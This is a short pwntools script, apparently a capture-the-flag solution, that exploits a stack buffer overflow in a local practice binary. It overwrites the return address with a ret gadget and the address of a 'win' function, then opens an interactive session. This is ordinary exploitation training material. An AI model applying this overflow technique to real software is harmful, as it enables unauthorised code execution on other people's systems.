from pwn import *
p =process('./pwn')
offset = 18
win = 0x400657
ret = 0x400287
payload = b'a' * 18 + p64(ret) + p64(win)
p.sendline(payload)
p.interactive()
